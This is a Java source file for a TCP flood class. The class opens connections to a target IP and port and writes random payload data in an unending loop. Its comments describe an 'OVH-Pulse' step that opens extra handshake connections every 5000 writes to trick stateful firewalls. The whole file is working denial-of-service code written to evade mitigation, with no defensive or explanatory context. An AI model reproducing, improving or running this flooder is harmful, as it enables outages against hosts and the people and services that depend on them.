import java.io.OutputStream;
import java.net.Socket;

class TcpFlood implements Runnable {
    private final String ip;
    private final int port;
    private final int packetSize;
    private final byte[] data;
    private final FastRandom random = new FastRandom();

    public TcpFlood(String ip, int port, int packetSize) {
        this.ip = ip;
        this.port = port;
        this.packetSize = packetSize;
        this.data = new byte[packetSize];
        random.nextBytes(this.data);
    }

    @Override
    public void run() {
        int pulseCounter = 0;
        while (!Thread.currentThread().isInterrupted()) {
            try (Socket socket = new Socket(this.ip, this.port)) {
                socket.setTcpNoDelay(true);
                socket.setSendBufferSize(1024 * 1024);
                
                OutputStream out = socket.getOutputStream();
                while (!Thread.currentThread().isInterrupted()) {
                    out.write(this.data);
                    
                    // OVH-Pulse: Every 5000 writes, perform a "pulse" connection
                    // This mimics a real client and tricks stateful firewalls
                    if (pulseCounter++ > 5000) {
                        try (Socket pulse = new Socket(this.ip, this.port)) {
                            // Handshake complete, auto-closed by try-with-resources
                        } catch (Exception ignored) {}
                        pulseCounter = 0;
                    }
                }
            } catch (Exception e) {
                try {
                    Thread.sleep(10L); 
                } catch (InterruptedException ie) {
                    Thread.currentThread().interrupt();
                }
            }
        }
    }
}
